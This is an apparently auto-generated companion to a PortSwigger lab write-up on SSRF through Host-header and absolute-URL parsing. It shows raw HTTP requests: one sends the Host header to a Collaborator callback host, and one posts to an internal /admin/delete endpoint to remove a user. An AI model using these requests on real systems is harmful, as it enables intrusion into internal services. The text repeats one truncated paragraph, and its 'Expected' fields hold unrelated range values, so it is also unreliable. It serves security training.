# SSRF via flawed request parsing

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-24A9B19FFE1C6350`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Host-Header-Attacks/HTTP-Host-Header-5/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Host-Header-Attacks/HTTP-Host-Header-5/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: SSRF via flawed request parsing! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: SSRF via flawed request parsing! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for SSRF via flawed request parsing and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Supply an absolute URL
- Supply an absolute URL (command 2)
- Supply an absolute URL (command 3)

## Tools

burpsuite

## Phases

### analysis: Supply an absolute URL

Although the request line typically specifies a relative path on the requested domain, many servers are also configured to understand requests for absolute URLs. The ambiguity caused by supplying both an absolute URL and a Host header can also lead to discrepancies between different systems. Officially, the request line should be given precedence when routing the request but, in practice, this isn't always the case. You can potentially exploit these discrepancies in much the same way as duplicat

Documented artifact:
GET https://0acb003203d56259c1f12b0600bb0082.web-security-academy.net/ HTTP/1.1
Host: 0acb003203d56259c1f12b0600bb0082.web-security-academy.net

**Expected:** From: 1
To: 254
Step: 1

### analysis: Supply an absolute URL (command 2)

Although the request line typically specifies a relative path on the requested domain, many servers are also configured to understand requests for absolute URLs. The ambiguity caused by supplying both an absolute URL and a Host header can also lead to discrepancies between different systems. Officially, the request line should be given precedence when routing the request but, in practice, this isn't always the case. You can potentially exploit these discrepancies in much the same way as duplicat

Documented artifact:
GET https://0acb003203d56259c1f12b0600bb0082.web-security-academy.net/ HTTP/1.1
Host: 9eoz6ajl2tt0qp3za6smz1jdy440ssgh.oastify.com

**Expected:** From: 1
To: 254
Step: 1

### analysis: Supply an absolute URL (command 3)

Although the request line typically specifies a relative path on the requested domain, many servers are also configured to understand requests for absolute URLs. The ambiguity caused by supplying both an absolute URL and a Host header can also lead to discrepancies between different systems. Officially, the request line should be given precedence when routing the request but, in practice, this isn't always the case. You can potentially exploit these discrepancies in much the same way as duplicat

Documented artifact:
POST https://0acb003203d56259c1f12b0600bb0082.web-security-academy.net/admin/delete HTTP/1.1
Host: {target_ip}
Content-Type: application/x-www-form-urlencoded
Content-Length: 53

csrf=BJ4knqqhfxImMkWSPkCbWxxnExwdBDfd&username=carlos

**Expected:** From: 1
To: 254
Step: 1

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Host-Header-Attacks/HTTP-Host-Header-5/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Host-Header-Attacks/HTTP-Host-Header-5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
